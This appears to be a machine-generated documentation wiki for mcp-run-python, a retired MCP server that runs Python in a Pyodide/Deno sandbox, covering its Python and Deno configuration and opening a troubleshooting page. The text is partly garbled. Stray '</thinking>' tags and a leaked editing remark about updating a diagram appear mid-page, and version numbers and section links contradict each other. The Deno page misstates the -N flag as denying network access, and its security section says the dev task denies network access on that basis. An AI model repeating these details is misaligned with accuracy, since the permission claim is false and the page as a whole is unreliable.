**Sources:** [pyproject.toml:33](), [pyproject.toml:60-61](), [pyproject.toml:63-78](), [pyproject.toml:79-91](), [pyproject.toml:46-58](), [mcp_run_python/deno/deno.jsonc:17-23](), [mcp_run_python/deno/deno.jsonc:4](), [mcp_run_python/deno/deno.jsonc:8-10](), [mcp_run_python/deno/deno.jsonc:24-29]()

## Key Configuration Settings

### Python Package Metadata

The `[project]` section in `pyproject.toml` defines core package metadata:

| Setting | Value | Purpose |
|---------|-------|---------|
| `name` | `"mcp-run-python"` | Package name on PyPI |
| `version` | `"0.0.21"` | Current version number |
| `requires-python` | `">=3.10"` | Minimum Python version |
| `dependencies` | `["mcp>=1.13.1"]` | Runtime dependencies |

**Sources:** [pyproject.toml:6-33]()

### Build Backend Configuration

The `[tool.uv.build-backend]` section controls package building:

| Setting | Value | Purpose |
|---------|-------|---------|
| `module-name` | `"mcp_run_python"` | Python module name |
| `module-root` | `""` | Module location (root) |
| `source-exclude` | `["node_modules"]` | Excluded from source distribution |
| `wheel-exclude` | `["node_modules"]` | Excluded from wheel |

**Sources:** [pyproject.toml:40-44]()

### CLI Entry Point

The `[project.scripts]` section defines the command-line interface:

```toml
[project.scripts]
mcp-run-python = "mcp_run_python._cli:cli"
```

This creates the `mcp-run-python` command that invokes the `cli()` function in [mcp_run_python/_cli.py]().

**Sources:** [pyproject.toml:60-61]()

### Code Quality Configuration

Code quality tools are configured in the `[tool.ruff]` and `[tool.basedpyright]` sections:

#### Ruff Configuration

| Setting | Value | Purpose |
|---------|-------|---------|
| `line-length` | `120` | Maximum line length |
| `target-version` | `"py310"` | Target Python version |
| `extend-select` | `["Q", "RUF100", "C90", "UP", "I"]` | Enabled linting rules |
| `quote-style` | `"single"` | Use single quotes |

**Sources:** [pyproject.toml:63-78]()

#### Basedpyright Configuration

| Setting | Value | Purpose |
|---------|-------|---------|
| `pythonVersion` | `"3.10"` | Target Python version |
| `typeCheckingMode` | `"strict"` | Strict type checking |
| `include` | `["build", "mcp_run_python", "tests", "examples"]` | Type-checked directories |

**Sources:** [pyproject.toml:79-91]()

### Deno Runtime Configuration

The `deno.jsonc` file configures the Deno runtime environment:

#### Imports Configuration

The `imports` section maps module specifiers to actual package locations:

```json
"imports": {
  "@modelcontextprotocol/sdk": "npm:@modelcontextprotocol/sdk@^1.17.5",
  "@std/cli": "jsr:@std/cli@^1.0.15",
  "@std/path": "jsr:@std/path@^1.0.8",
  "pyodide": "npm:pyodide@0.28.2",
  "zod": "npm:zod@^3.24.4"
}
```

This allows TypeScript files to import using simple specifiers like `import { Server } from '@modelcontextprotocol/sdk/server/index.js'`.

**Sources:** [mcp_run_python/deno/deno.jsonc:17-23]()

#### Compiler Options

| Setting | Value | Purpose |
|---------|-------|---------|
| `noUncheckedIndexedAccess` | `true` | Require index access checks |

**Sources:** [mcp_run_python/deno/deno.jsonc:8-10]()

#### Development Tasks

The `tasks` section defines common development commands:

| Task | Command | Purpose |
|------|---------|---------|
| `dev` | `deno run -N -R=node_modules -W=node_modules src/main.ts` | Run server with permissions |
| `lint` | `deno lint` | Lint TypeScript code |
| `typecheck` | `deno check src` | Type-check TypeScript |
| `format` | `deno fmt` | Format TypeScript code |

**Sources:** [mcp_run_python/deno/deno.jsonc:11-16]()

## Configuration Validation and Constraints

The following constraints are enforced across configuration files:

```mermaid
graph TB
    subgraph "Version Constraints"
        PythonVersion["Python >=3.10<br/>pyproject.toml:32"]
        MCPVersion["mcp >=1.13.1<br/>pyproject.toml:33"]
        MCPSDKVersion["@modelcontextprotocol/sdk ^1.17.5<br/>deno.jsonc:18"]
        PyodideVersion["pyodide 0.28.2<br/>deno.jsonc:21"]
    end
    
    subgraph "Code Quality Constraints"
        LineLength["Line Length = 120<br/>Both configs"]
        QuoteStyle["Single Quotes<br/>Both configs"]
        TypeStrictness["Strict Type Checking<br/>basedpyright + Deno"]
    end
    
    subgraph "Compatibility"
        CrossLang["Python ↔ TypeScript<br/>Communication"]
        ProtocolVersion["MCP Protocol Version<br/>Alignment"]
    end
    
    MCPVersion --> CrossLang
    MCPSDKVersion --> CrossLang
    CrossLang --> ProtocolVersion
    
    PythonVersion --> TypeStrictness
    
    PyodideVersion --> PythonVersion
```

**Sources:** [pyproject.toml:32-33](), [pyproject.toml:64](), [pyproject.toml:77](), [pyproject.toml:79-82](), [mcp_run_python/deno/deno.jsonc:8-10](), [mcp_run_python/deno/deno.jsonc:18](), [mcp_run_python/deno/deno.jsonc:21](), [mcp_run_python/deno/deno.jsonc:25-26]()

## Configuration-Driven System Behavior

Configuration settings directly influence system behavior at multiple levels:

### Dependency Resolution

The `dependencies` in `pyproject.toml` and `imports` in `deno.jsonc` determine which external libraries are available:

- Python runtime: `mcp>=1.13.1` provides the `ClientSession` used in [mcp_run_python/main.py]() and [mcp_run_python/code_sandbox.py]()
- Deno runtime: `@modelcontextprotocol/sdk` provides the `Server` class used in [mcp_run_python/deno/src/main.ts]()
- Pyodide: Version `0.28.2` determines which Python features and packages are available in the sandbox

### Build Artifacts

The `[tool.uv.build-backend]` configuration controls what gets included in the distributed wheel:

- `source-exclude` and `wheel-exclude` prevent `node_modules/` from being packaged
- `module-name` sets the installed module to `mcp_run_python`
- `module-root` indicates the package is at the repository root

### Development Workflow

Configuration files enable a consistent development workflow:

- `pyproject.toml` defines development dependencies that are installed via `uv sync --dev`
- `deno.jsonc` tasks provide shortcuts for common operations: `deno task dev`, `deno task lint`
- Pre-commit hooks (configured elsewhere) enforce `ruff` and `basedpyright` rules from `pyproject.toml`

**Sources:** [pyproject.toml:33](), [pyproject.toml:40-44](), [pyproject.toml:46-58](), [mcp_run_python/deno/deno.jsonc:11-16](), [mcp_run_python/deno/deno.jsonc:17-23]()

## See Also

- [Python Configuration](#9.1) - Detailed breakdown of `pyproject.toml` settings
- [Deno Configuration](#9.2) - Detailed breakdown of `deno.jsonc` settings
- [Build System](#7.2) - How configuration affects the build process
- [Development Guide](#7) - Using configuration in development workflows

---

# Page: Python Configuration

# Python Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [pyproject.toml](pyproject.toml)
- [uv.lock](uv.lock)

</details>



This page documents the Python configuration for mcp-run-python, primarily defined in `pyproject.toml`. This configuration controls the build system, project metadata, dependencies, entry points, and code quality tooling for the Python components of the project.

For Deno/TypeScript configuration, see [Deno Configuration](#9.2). For information about how dependencies are managed at runtime in the sandbox environment, see [Dependency Management](#5.5).

Sources: [pyproject.toml:1-91]()

## Configuration File Structure

The `pyproject.toml` file is organized into distinct sections that control different aspects of the Python project:

```mermaid
graph TB
    Root["pyproject.toml"]
    
    Root --> BuildSystem["[build-system]"]
    Root --> Project["[project]"]
    Root --> UVBackend["[tool.uv.build-backend]"]
    Root --> DepGroups["[dependency-groups]"]
    Root --> Scripts["[project.scripts]"]
    Root --> Ruff["[tool.ruff]"]
    Root --> BasedPyright["[tool.basedpyright]"]
    
    BuildSystem --> Requires["requires"]
    BuildSystem --> Backend["build-backend"]
    
    Project --> Metadata["name, version, description"]
    Project --> Authors["authors"]
    Project --> Classifiers["classifiers"]
    Project --> PythonReq["requires-python"]
    Project --> RuntimeDeps["dependencies"]
    Project --> URLs["urls"]
    
    UVBackend --> ModuleName["module-name"]
    UVBackend --> Excludes["source-exclude, wheel-exclude"]
    
    DepGroups --> DevDeps["dev"]
    
    Scripts --> CLI["mcp-run-python"]
    
    Ruff --> RuffLint["lint settings"]
    Ruff --> RuffFormat["format settings"]
    
    BasedPyright --> TypeCheck["type checking mode"]
    BasedPyright --> Reports["report settings"]
```

Sources: [pyproject.toml:1-91]()

## Build System Configuration

The project uses `uv_build` as its build backend, which is a modern Python packaging tool that provides fast dependency resolution and builds.

### Build Backend Settings

| Configuration Key | Value | Purpose |
|------------------|-------|---------|
| `requires` | `["uv_build>=0.8.10"]` | Specifies build-time dependency on uv_build |
| `build-backend` | `"uv_build"` | Declares uv_build as the PEP 517 build backend |

Sources: [pyproject.toml:1-3]()

### UV Build Backend Configuration

The `[tool.uv.build-backend]` section customizes the uv_build behavior:

| Setting | Value | Description |
|---------|-------|-------------|
| `module-name` | `"mcp_run_python"` | Python module name for the package |
| `module-root` | `""` | Root directory for module (empty = project root) |
| `source-exclude` | `["node_modules"]` | Exclude node_modules from source distribution |
| `wheel-exclude` | `["node_modules"]` | Exclude node_modules from wheel distribution |

The exclusion of `node_modules` prevents Deno dependencies from being included in the Python package distribution, keeping the wheel size minimal.

Sources: [pyproject.toml:40-44]()

## Project Metadata

```mermaid
graph LR
    subgraph ProjectIdentity["Project Identity"]
        Name["name: mcp-run-python"]
        Version["version: 0.0.22"]
        Description["description: MCP server..."]
    end
    
    subgraph LegalAttribution["Legal & Attribution"]
        Authors["authors: Samuel Colvin"]
        License["license: MIT"]
        Readme["readme: README.md"]
    end
    
    subgraph PythonCompatibility["Python Compatibility"]
        RequiresPy["requires-python: >=3.10"]
        Classifiers["classifiers: Python 3.10-3.14"]
    end
    
    subgraph Links["Links"]
        Homepage["Homepage"]
        Source["Source"]
        Changelog["Changelog"]
    end
    
    Name --> PyPI["PyPI Package"]
    Version --> PyPI
    License --> PyPI
    Authors --> PyPI
    RequiresPy --> PyPI
    Classifiers --> PyPI
```
</thinking>

Since the classifiers include Python 3.14 (line 21), I should update that in the diagram as well.

Sources: [pyproject.toml:5-38]()

### Version and Identity

The project is currently at version `0.0.22` with the package name `mcp-run-python` on PyPI. The description identifies it as "Model Context Protocol server to run Python code in a sandbox."

Sources: [pyproject.toml:6-8]()

### Python Version Support

The project supports Python 3.10 and later:

- **Minimum version**: `>=3.10` [pyproject.toml:33]()
- **Tested versions**: 3.10, 3.11, 3.12, 3.13, 3.14 [pyproject.toml:17-21]()
- **Type checking target**: 3.10 [pyproject.toml:81]()

This ensures compatibility across modern Python versions while maintaining type safety for older versions.

Sources: [pyproject.toml:17-21](), [pyproject.toml:33](), [pyproject.toml:81]()

### Platform Support

The classifiers indicate support for:

- **Operating Systems**: Unix, POSIX/Linux, MacOS X [pyproject.toml:26-29]()
- **Environments**: Console, MacOS X [pyproject.toml:28-29]()

Note that Windows is not explicitly listed, reflecting the Unix-oriented nature of the Deno/subprocess architecture.

Sources: [pyproject.toml:26-29]()

## Runtime Dependencies

```mermaid
graph TB
    MCPRunPython["mcp-run-python"]
    
    MCPRunPython --> MCP["mcp >= 1.13.1"]
    
    MCP --> MCPFeatures["MCP Protocol Implementation<br/>ClientSession<br/>Server<br/>Transport"]
    
    style MCPRunPython fill:#f9f9f9
    style MCP fill:#e8e8e8
```

The project has a single runtime dependency:

| Package | Version Constraint | Purpose |
|---------|-------------------|---------|
| `mcp` | `>=1.13.1` | Model Context Protocol SDK for client/server communication |

The `mcp` package provides the core protocol implementation used by the MCP server in `main.ts` and the client session management in `code_sandbox.py`.

Sources: [pyproject.toml:34]()

## Development Dependencies

Development dependencies are organized under `[dependency-groups]` in a `dev` group:

```mermaid
graph TB
    DevGroup["dev dependency group"]
    
    DevGroup --> TypeChecking["Type Checking"]
    DevGroup --> Testing["Testing"]
    DevGroup --> Linting["Linting"]
    DevGroup --> Coverage["Coverage"]
    DevGroup --> Integration["Integration"]
    
    TypeChecking --> BasedPyright["basedpyright >= 1.31.3"]
    
    Testing --> Pytest["pytest >= 8.3.3"]
    Testing --> PytestPretty["pytest-pretty >= 1.2.0"]
    Testing --> InlineSnapshot["inline-snapshot >= 0.19.3"]
    Testing --> DirtyEquals["dirty-equals >= 0.9.0"]
    Testing --> HTTPX["httpx >= 0.28.1"]
    Testing --> Micropip["micropip >= 0.9.0<br/>(Python 3.12+)"]
    
    Linting --> Ruff["ruff >= 0.12.11"]
    
    Coverage --> CoveragePkg["coverage >= 7.10.6"]
    
    Integration --> PydanticAI["pydantic-ai-slim[anthropic,mcp] >= 0.8.1"]
```

Sources: [pyproject.toml:47-59]()

### Development Dependency Categories

| Category | Packages | Purpose |
|----------|----------|---------|
| **Type Checking** | `basedpyright` | Static type analysis with strict mode |
| **Testing** | `pytest`, `pytest-pretty`, `inline-snapshot`, `dirty-equals`, `httpx`, `micropip` | Test execution, assertion helpers, HTTP testing, Pyodide testing |
| **Linting** | `ruff` | Fast Python linter and formatter |
| **Coverage** | `coverage` | Code coverage measurement and reporting |
| **Integration** | `pydantic-ai-slim[anthropic,mcp]` | Pydantic AI integration testing |

### Conditional Dependencies

The `micropip` package includes a Python version marker:

```toml
"micropip>=0.9.0; python_version >= '3.12'"
```

This conditional dependency is only installed on Python 3.12+ because micropip (used in Pyodide) requires features from newer Python versions.

Sources: [pyproject.toml:53]()

## Entry Points Configuration

The project registers a single CLI entry point:

```mermaid
graph LR
    Script["[project.scripts]"]
    
    Script --> EntryPoint["mcp-run-python = mcp_run_python._cli:cli"]
    
    EntryPoint --> Command["$ mcp-run-python"]
    
    Command --> CLIFunction["mcp_run_python._cli.cli()"]
    
    CLIFunction --> Modes["stdio mode<br/>http mode<br/>direct mode"]
```

| Command | Module Path | Function | Description |
|---------|-------------|----------|-------------|
| `mcp-run-python` | `mcp_run_python._cli` | `cli` | Main CLI entry point |

This configuration creates the `mcp-run-python` command that users can execute after installation. The entry point targets the `cli()` function in `_cli.py`, which handles command-line argument parsing and mode selection.

Sources: [pyproject.toml:61-62]()

## Ruff Configuration

Ruff is configured as both a linter and formatter with specific rules and formatting preferences:

### Core Settings

```mermaid
graph TB
    RuffConfig["[tool.ruff]"]
    
    RuffConfig --> LineLength["line-length: 120"]
    RuffConfig --> TargetVersion["target-version: py310"]
    RuffConfig --> Lint["[tool.ruff.lint]"]
    RuffConfig --> Format["[tool.ruff.format]"]
    
    Lint --> ExtendSelect["extend-select:<br/>Q, RUF100, C90, UP, I"]
    Lint --> Flake8Quotes["flake8-quotes:<br/>single quotes"]
    Lint --> Isort["isort:<br/>combine-as-imports"]
    Lint --> McCabe["mccabe:<br/>max-complexity: 18"]
    Lint --> Pydocstyle["pydocstyle:<br/>convention: google"]
    
    Format --> QuoteStyle["quote-style: single"]
```

Sources: [pyproject.toml:64-78]()

### Linting Rules

| Rule Category | Code | Description |
|--------------|------|-------------|
| **Quotes** | `Q` | Enforce consistent quote usage |
| **Ruff-specific** | `RUF100` | Detect unused noqa comments |
| **Complexity** | `C90` | McCabe complexity checking |
| **Upgrades** | `UP` | Suggest Python syntax upgrades |
| **Import Sorting** | `I` | isort-compatible import ordering |

### Formatting Configuration

| Setting | Value | Purpose |
|---------|-------|---------|
| `line-length` | `120` | Maximum line length for code |
| `quote-style` | `single` | Use single quotes for strings |
| `inline-quotes` | `single` | Single quotes for inline strings |
| `multiline-quotes` | `double` | Double quotes for multiline strings |
| `combine-as-imports` | `true` | Combine imports from same module |

### Complexity Limits

The McCabe complexity limit is set to `18` [pyproject.toml:72](), which allows reasonably complex functions while preventing overly convoluted logic.

Sources: [pyproject.toml:64-78]()

## BasedPyright Configuration

BasedPyright provides strict type checking for the Python codebase:

```mermaid
graph TB
    BasedPyright["[tool.basedpyright]"]
    
    BasedPyright --> CoreSettings["Core Settings"]
    BasedPyright --> Reports["Report Settings"]
    BasedPyright --> Paths["Path Configuration"]
    
    CoreSettings --> PythonVer["pythonVersion: 3.10"]
    CoreSettings --> TypeMode["typeCheckingMode: strict"]
    
    Reports --> UnnecessaryIgnore["reportUnnecessaryTypeIgnoreComment: true"]
    Reports --> IgnoreNoRule["reportIgnoreCommentWithoutRule: true"]
    Reports --> UnusedParam["reportUnusedParameter: true"]
    Reports --> IncompatOverride["reportIncompatibleUnannotatedOverride: true"]
    Reports --> ImplicitAbstract["reportImplicitAbstractClass: true"]
    Reports --> MissingStubs["reportMissingTypeStubs: false"]
    Reports --> MissingModule["reportMissingModuleSource: false"]
    
    Paths --> Include["include:<br/>build, mcp_run_python, tests, examples"]
    Paths --> Venv["venv: .venv"]
```

Sources: [pyproject.toml:80-92]()

### Type Checking Configuration

| Setting | Value | Rationale |
|---------|-------|-----------|
| `pythonVersion` | `"3.10"` | Target oldest supported Python version |
| `typeCheckingMode` | `"strict"` | Enable all type checking rules |
| `venv` | `".venv"` | Virtual environment location |

### Enabled Reports

The following reports are explicitly enabled to enforce code quality:

| Report | Description |
|--------|-------------|
| `reportUnnecessaryTypeIgnoreComment` | Detect `type: ignore` comments that are no longer needed |
| `reportIgnoreCommentWithoutRule` | Require specific error codes in `type: ignore` comments |
| `reportUnusedParameter` | Flag function parameters that are never used |
| `reportIncompatibleUnannotatedOverride` | Ensure overridden methods have compatible signatures |
| `reportImplicitAbstractClass` | Detect classes that should be marked abstract |

### Disabled Reports

Two reports are disabled to reduce noise:

- `reportMissingTypeStubs`: Many third-party packages lack type stubs
- `reportMissingModuleSource`: Not relevant for installed packages

Sources: [pyproject.toml:88-89]()

### Analyzed Directories

Type checking covers all Python code in the project:

| Directory | Purpose |
|-----------|---------|
| `build` | Build scripts and code generation |
| `mcp_run_python` | Main package code |
| `tests` | Test suite |
| `examples` | Example scripts |

Sources: [pyproject.toml:90]()

## Configuration Dependencies

The various configuration sections work together to ensure code quality:

```mermaid
graph TD
    DevInstall["uv sync --dev"]
    
    DevInstall --> InstallRuff["Install ruff"]
    DevInstall --> InstallBasedPyright["Install basedpyright"]
    DevInstall --> InstallPytest["Install pytest"]
    DevInstall --> InstallCoverage["Install coverage"]
    
    InstallRuff --> RuffConfig["[tool.ruff]"]
    InstallBasedPyright --> BasedPyrightConfig["[tool.basedpyright]"]
    
    RuffConfig --> PreCommit["Pre-commit hooks"]
    BasedPyrightConfig --> PreCommit
    
    RuffConfig --> CI["CI Pipeline"]
    BasedPyrightConfig --> CI
    InstallPytest --> CI
    InstallCoverage --> CI
    
    CI --> QualityGate["Quality Gate<br/>95% coverage<br/>No type errors<br/>No lint issues"]
```

Sources: [pyproject.toml:46-91]()

---

# Page: Deno Configuration

# Deno Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/deno.jsonc](mcp_run_python/deno/deno.jsonc)
- [mcp_run_python/deno/deno.lock](mcp_run_python/deno/deno.lock)

</details>



This document describes the Deno runtime configuration for mcp-run-python, including dependency management, compiler options, task definitions, and formatting rules. The configuration is defined in [mcp_run_python/deno/deno.jsonc:1-30]() and its lockfile [mcp_run_python/deno/deno.lock:1-537]().

For Python-specific configuration including pyproject.toml settings and tool configurations, see [Python Configuration](#10.1). For the broader build system that orchestrates both Python and Deno components, see [Build System](#8.2).

## Overview

The Deno configuration serves three primary functions:
1. **Dependency Management**: Specifies npm and JSR package imports
2. **Development Tasks**: Defines commands for running, linting, and type-checking
3. **Compiler Settings**: Configures TypeScript compilation and formatting

## Configuration Structure

### Basic Metadata

| Setting | Value | Purpose |
|---------|-------|---------|
| `name` | `"mcp-run-python"` | Package identifier |
| `license` | `"MIT"` | License type |
| `nodeModulesDir` | `"auto"` | Creates node_modules for npm compatibility |
| `exports` | `"./src/main.ts"` | Entry point for `main.ts` |

The `nodeModulesDir: "auto"` setting ([mcp_run_python/deno/deno.jsonc:4]()) creates a `node_modules` directory, enabling npm packages that rely on Node.js module resolution. This is required for the `@modelcontextprotocol/sdk` and `pyodide` packages.

**Sources**: [mcp_run_python/deno/deno.jsonc:1-7]()

### Compiler Options

**Compiler Option Configuration**
```mermaid
graph TB
    Config["deno.jsonc<br/>compilerOptions"]
    Option["noUncheckedIndexedAccess: true"]
    
    Config -->|defines| Option
    
    subgraph "Type Checking Impact"
        MainTS["src/main.ts"]
        RunCodeTS["src/runCode.ts"]
        PrepEnvTS["src/prepareEnvCode.ts"]
        PolyfillTS["src/polyfill.ts"]
    end
    
    Option -->|"enforces undefined checks on"| MainTS
    Option -->|"enforces undefined checks on"| RunCodeTS
    Option -->|"enforces undefined checks on"| PrepEnvTS
    Option -->|"enforces undefined checks on"| PolyfillTS
```

The `noUncheckedIndexedAccess: true` setting ([mcp_run_python/deno/deno.jsonc:9]()) enforces strict type checking for indexed access operations. Array element access and object property access by index must include explicit undefined checks, preventing `TypeError` at runtime.

**Sources**: [mcp_run_python/deno/deno.jsonc:8-10]()

## Development Tasks

**Task Execution Flow**
```mermaid
graph TB
    subgraph "deno.jsonc tasks"
        DevTask["dev:<br/>deno run -N -R=node_modules -W=node_modules src/main.ts"]
        LintTask["lint:<br/>deno lint"]
        TypecheckTask["typecheck:<br/>deno check src"]
        FormatTask["format:<br/>deno fmt"]
    end
    
    subgraph "Permission Flags"
        FlagN["-N<br/>--deny-net"]
        FlagR["-R=node_modules<br/>--read=node_modules"]
        FlagW["-W=node_modules<br/>--write=node_modules"]
    end
    
    subgraph "TypeScript Sources"
        MainTS["src/main.ts"]
        RunCodeTS["src/runCode.ts"]
        PrepEnvCodeTS["src/prepareEnvCode.ts"]
        PolyfillTS["src/polyfill.ts"]
    end
    
    DevTask -->|applies| FlagN
    DevTask -->|applies| FlagR
    DevTask -->|applies| FlagW
    DevTask -->|executes| MainTS
    
    LintTask -->|checks| MainTS
    LintTask -->|checks| RunCodeTS
    TypecheckTask -->|validates| MainTS
    TypecheckTask -->|validates| RunCodeTS
    FormatTask -->|formats| MainTS
```

| Task | Command | Function |
|------|---------|----------|
| `dev` | `deno run -N -R=node_modules -W=node_modules src/main.ts` | Execute `main.ts` with restricted permissions |
| `lint` | `deno lint` | Run Deno linter on source files |
| `typecheck` | `deno check src` | Type-check TypeScript sources |
| `format` | `deno fmt` | Apply formatting rules |

The `dev` task ([mcp_run_python/deno/deno.jsonc:12]()) restricts Deno permissions:
- `-N` (or `--deny-net`): No network access
- `-R=node_modules` (or `--read=node_modules`): File read restricted to `node_modules/`
- `-W=node_modules` (or `--write=node_modules`): File write restricted to `node_modules/`

**Sources**: [mcp_run_python/deno/deno.jsonc:11-16]()

## Dependency Management

### Import Mappings

**Import Map to Code Entity Mapping**
```mermaid
graph TB
    subgraph "deno.jsonc imports"
        MCPImport["@modelcontextprotocol/sdk"]
        StdCli["@std/cli"]
        StdPath["@std/path"]
        PyodideImport["pyodide"]
        ZodImport["zod"]
    end
    
    subgraph "src/main.ts imports"
        ImportMCP["import { Server, StdioServerTransport } from '@modelcontextprotocol/sdk'"]
        ImportCli["import { parseArgs } from '@std/cli'"]
        ImportPath["import { join } from '@std/path'"]
        ImportZod["import { z } from 'zod'"]
    end
    
    subgraph "src/runCode.ts imports"
        ImportPyodide["import { loadPyodide, type PyodideInterface } from 'pyodide'"]
    end
    
    MCPImport -->|resolves| ImportMCP
    StdCli -->|resolves| ImportCli
    StdPath -->|resolves| ImportPath
    ZodImport -->|resolves| ImportZod
    PyodideImport -->|resolves| ImportPyodide
```

### Dependency List

| Import Alias | Package Specifier | Version | Used In |
|-------------|-------------------|---------|---------|
| `@modelcontextprotocol/sdk` | `npm:@modelcontextprotocol/sdk` | `^1.17.5` | `src/main.ts` (Server, StdioServerTransport, StreamableHTTP) |
| `@std/cli` | `jsr:@std/cli` | `^1.0.15` | `src/main.ts` (parseArgs) |
| `@std/path` | `jsr:@std/path` | `^1.0.8` | `src/main.ts` (join) |
| `pyodide` | `npm:pyodide` | `0.28.2` | `src/runCode.ts` (loadPyodide, PyodideInterface) |
| `zod` | `npm:zod` | `^3.24.4` | `src/main.ts` (z) |

**Sources**: [mcp_run_python/deno/deno.jsonc:17-23]()

### Lockfile Management

**Lockfile Dependency Resolution**
```mermaid
graph TB
    subgraph "deno.lock structure"
        Version["version: 5"]
        Specifiers["specifiers"]
        JSRSection["jsr"]
        NPMSection["npm"]
        WorkspaceSection["workspace"]
    end
    
    subgraph "Direct Dependencies (specifiers)"
        MCPSpec["npm:@modelcontextprotocol/sdk@^1.17.5 →<br/>1.17.5_express@5.1.0_zod@3.25.76"]
        PyodideSpec["npm:pyodide@0.28.2 → 0.28.2"]
        ZodSpec["npm:zod@^3.24.4 → 3.25.76"]
        CliSpec["jsr:@std/cli@^1.0.15 → 1.0.20"]
        PathSpec["jsr:@std/path@^1.0.8 → 1.0.8"]
    end
    
    subgraph "Transitive npm Dependencies"
        Express["express@5.1.0"]
        ExpressRateLimit["express-rate-limit@7.5.1"]
        CORS["cors@2.8.5"]
        BodyParser["body-parser@2.2.0"]
        WS["ws@8.18.3"]
        Plus60["+ 60 more packages"]
    end
    
    Specifiers -->|defines| MCPSpec
    Specifiers -->|defines| PyodideSpec
    Specifiers -->|defines| ZodSpec
    Specifiers -->|defines| CliSpec
    Specifiers -->|defines| PathSpec
    
    MCPSpec -->|requires| Express
    MCPSpec -->|requires| ExpressRateLimit
    MCPSpec -->|requires| CORS
    Express -->|requires| BodyParser
    PyodideSpec -->|requires| WS
    Express -->|requires| Plus60
```

| Lockfile Section | Purpose | Entry Count |
|-----------------|---------|-------------|
| `specifiers` | Direct dependency version resolution | 5 entries |
| `jsr` | JSR package integrity hashes | 2 packages (@std/cli, @std/path) |
| `npm` | Full npm dependency tree with SHA-512 hashes | 67 packages |
| `workspace` | Workspace-level dependency list | 5 direct dependencies |

The MCP SDK resolution ([mcp_run_python/deno/deno.lock:20-35]()) shows the full version string `1.17.5_express@5.1.0_zod@3.25.76`, indicating peer dependency compatibility with specific versions of `express` and `zod`. All packages include integrity hashes for verification.

**Sources**: [mcp_run_python/deno/deno.lock:1-540]()

## Formatting Configuration

| Setting | Value | Effect |
|---------|-------|--------|
| `lineWidth` | 120 | Maximum line length |
| `semiColons` | false | No semicolons |
| `singleQuote` | true | Single quotes for strings |
| `include` | `["src"]` | Format only `src/` directory |

Applied by `deno fmt` ([mcp_run_python/deno/deno.jsonc:24-29]()).

**Sources**: [mcp_run_python/deno/deno.jsonc:24-30]()

## Configuration Usage in System

**System Integration Flow**
```mermaid
graph TB
    subgraph "Python Layer"
        PrepareEnvFunc["async_prepare_deno_env()<br/>in main.py"]
        CodeSandboxFunc["code_sandbox()<br/>in code_sandbox.py"]
        RunMCPServer["run_mcp_server()<br/>in main.py"]
    end
    
    subgraph "File System"
        DenoJSON["mcp_run_python/deno/deno.jsonc"]
        DenoLock["mcp_run_python/deno/deno.lock"]
        TempDir["tempfile.mkdtemp()<br/>temporary directory"]
    end
    
    subgraph "Subprocess Execution"
        DenoInstall["subprocess: deno run main.ts noop --deps=..."]
        DenoServer["subprocess: deno run main.ts {mode}"]
    end
    
    subgraph "TypeScript Entry Points"
        MainTS["src/main.ts"]
        RunCodeTS["src/runCode.ts"]
        PrepEnvCodeTS["src/prepareEnvCode.ts"]
    end
    
    CodeSandboxFunc -->|calls| PrepareEnvFunc
    RunMCPServer -->|calls| PrepareEnvFunc
    
    PrepareEnvFunc -->|reads| DenoJSON
    PrepareEnvFunc -->|copies to| TempDir
    PrepareEnvFunc -->|spawns| DenoInstall
    
    DenoInstall -->|uses| DenoJSON
    DenoInstall -->|uses| DenoLock
    DenoInstall -->|executes| MainTS
    DenoInstall -->|runs| PrepEnvCodeTS
    
    PrepareEnvFunc -->|spawns| DenoServer
    DenoServer -->|executes| MainTS
    MainTS -->|imports| RunCodeTS
```

The configuration is integrated at multiple system layers:

1. **Environment Preparation**: `async_prepare_deno_env()` in [main.py]() copies `deno.jsonc` and `deno.lock` to a temporary directory
2. **Dependency Installation**: First subprocess executes `deno run main.ts noop --deps=...`, which uses `deno.lock` for exact versions
3. **Server Startup**: Second subprocess executes `deno run main.ts {mode}`, where `main.ts` is defined by `exports` in [mcp_run_python/deno/deno.jsonc:6]()
4. **Import Resolution**: The `imports` section ([mcp_run_python/deno/deno.jsonc:17-23]()) resolves bare specifiers in `src/main.ts` and `src/runCode.ts`
5. **Type Checking**: `noUncheckedIndexedAccess` ([mcp_run_python/deno/deno.jsonc:9]()) enforces strict typing during Deno's type-check phase

**Sources**: [mcp_run_python/deno/deno.jsonc:1-30](), [mcp_run_python/deno/deno.lock:1-540]()

## Security Considerations

The configuration implements several security measures:

1. **Restricted Permissions**: The `dev` task denies network access and limits filesystem access
2. **Dependency Pinning**: All dependencies are locked with integrity hashes
3. **Type Safety**: `noUncheckedIndexedAccess` prevents undefined access errors
4. **Minimal Dependencies**: Only five direct dependencies reduce attack surface

These measures align with the broader security model described in [Security and Isolation](#6).

**Sources**: [mcp_run_python/deno/deno.jsonc:1-30](), [mcp_run_python/deno/deno.lock:1-537]()

---

# Page: Troubleshooting

# Troubleshooting

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)
- [tests/test_sandbox.py](tests/test_sandbox.py)

</details>



**⚠️ PROJECT RETIREMENT NOTICE**: This project has been retired and archived. See [Important Security Notice](#2) for details on the critical vulnerabilities that led to retirement. The successor project [Monty](https://github.com/pydantic/monty) addresses these issues with better security, lower latency, and easier installation.

This page provides solutions to common issues encountered when using mcp-run-python for historical/educational purposes. It covers installation problems, dependency failures, code execution errors, and debugging techniques. For general usage patterns, see [Usage Patterns](#4). For comprehensive security limitations, see [Security and Sandboxing](#7).

---
</thinking>

## Project Status Context

```mermaid
graph TB
    Project["mcp-run-python<br/>(RETIRED & ARCHIVED)"]
    
    subgraph "Critical Security Issues"
        JS["Arbitrary JavaScript Execution<br/>via Pyodide"]
        Taint["Runtime Tainting<br/>Persistent State Corruption"]
        Files["File System Access<br/>Read/Write to Runtime Files"]
        Memory["Memory Exhaustion<br/>No Resource Limits"]
    end
    
    subgraph "Architectural Limitations"
        Pyodide["Pyodide Design<br/>Not a Security Sandbox"]
        Deno["Deno Runtime<br/>No Memory Limiting"]
    end
    
    Successor["Monty Project<br/>Better Security & Performance"]
    
    Project --> JS
    Project --> Taint
    Project --> Files
    Project --> Memory
    
    JS --> Pyodide
    Taint --> Pyodide
    Files --> Deno
    Memory --> Deno
    
    Project -.replaced by.-> Successor
```

The troubleshooting information below is preserved for users who need to maintain existing deployments or understand the system's behavior. **Do not use this project for new deployments involving untrusted code execution.**

**Sources:** [README.md:19-35]()

---

